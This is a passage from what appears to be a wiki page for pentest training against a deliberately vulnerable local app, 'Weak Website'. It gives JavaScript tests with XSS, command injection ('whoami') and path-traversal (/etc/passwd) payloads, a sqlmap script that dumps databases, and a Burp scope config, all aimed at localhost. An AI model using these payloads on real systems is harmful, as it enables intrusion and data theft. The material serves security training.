        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({email: 'admin@test.com', password: 'password123'})
    });
    const authData = await authResponse.json();
    
    if (authData.token) {
        const xssResponse = await fetch('http://localhost:8080/posts/create', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': `Bearer ${authData.token}`
            },
            body: JSON.stringify({content: '<script>alert("XSS Test")</script>'})
        });
        console.log('XSS Test Result:', xssResponse.ok ? 'SUCCESS' : 'FAILED');
    }
}

// Quick command injection test
async function quickCommandTest() {
    const response = await fetch('http://localhost:8080/file/execute', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({command: 'whoami'})
    });
    const data = await response.json();
    console.log('Command Injection Result:', data.output ? 'SUCCESS' : 'FAILED');
    if (data.output) console.log('Output:', data.output);
}

// Quick path traversal test
async function quickPathTest() {
    const response = await fetch('http://localhost:8080/file/retrieve?path=../../../../etc/passwd');
    const text = await response.text();
    console.log('Path Traversal Result:', (text.length > 50 && text.includes('root:')) ? 'SUCCESS' : 'FAILED');
}

// Run all quick tests
async function runQuickTests() {
    console.log('🚀 Running quick vulnerability tests...');
    await quickSQLTest();
    await quickXSSTest();
    await quickCommandTest();
    await quickPathTest();
    console.log('✅ Quick tests complete!');
}

// Usage: runQuickTests()
```

## Specialized Testing Tools

### SQLMap Integration Script
```bash
#!/bin/bash
# sqlmap_weak_website.sh - SQLMap testing for Weak Website

BASE_URL="http://localhost:8080"

echo "🔍 SQLMap Testing for Weak Website"

# Test login endpoint
echo "Testing login endpoint with SQLMap..."
sqlmap -u "$BASE_URL/auth/login" \
  --method POST \
  --data '{"email":"test","password":"test"}' \
  --headers="Content-Type: application/json" \
  --batch \
  --level 3 \
  --risk 3 \
  --dbs \
  --random-agent

# Test with custom injection point
echo "Testing with custom injection point..."
sqlmap -u "$BASE_URL/auth/login" \
  --method POST \
  --data '{"email":"*","password":"test"}' \
  --headers="Content-Type: application/json" \
  --batch \
  --dump-all \
  --exclude-sysdbs

echo "SQLMap testing complete!"
```

### Burp Suite Configuration
```bash
#!/bin/bash
# burp_setup.sh - Configure Burp Suite for Weak Website testing

echo "🔧 Burp Suite Configuration for Weak Website"

# Create Burp project file
cat > weak_website_burp_config.json << 'EOF'
{
  "target": {
    "scope": {
      "include": [
        {
          "enabled": true,
          "protocol": "http",
          "host": "localhost",
          "port": "8080"
        },
        {
          "enabled": true,
          "protocol": "http",
          "host": "localhost",
          "port": "8081"
        }
      ]
    }
  },
  "scanner": {
    "scan_accuracy": "normal",
    "scan_speed": "normal"
  }
}
EOF

echo "✅ Burp configuration created: weak_website_burp_config.json"
echo "Import this configuration into Burp Suite Professional"
echo ""
echo "Recommended Burp extensions for this target:"
echo "  - Active Scan++"
echo "  - SQLiPy"
echo "  - XSS Validator"
echo "  - CSRF Scanner"
echo "  - JWT Editor"
```

---

**Next Steps**:
- Use these tools with [[Testing Methodology|Testing-Methodology]] for systematic testing
- Configure environment using [[Configuration|Configuration]] guide
- Troubleshoot issues with [[Troubleshooting|Troubleshooting]] guide

**Related Topics**:
- [[SQL Injection|SQL-Injection]] - Specific SQL injection techniques
- [[Cross-Site Scripting|Cross-Site-Scripting]] - XSS exploitation methods
- [[Command Injection|Command-Injection]] - System command execution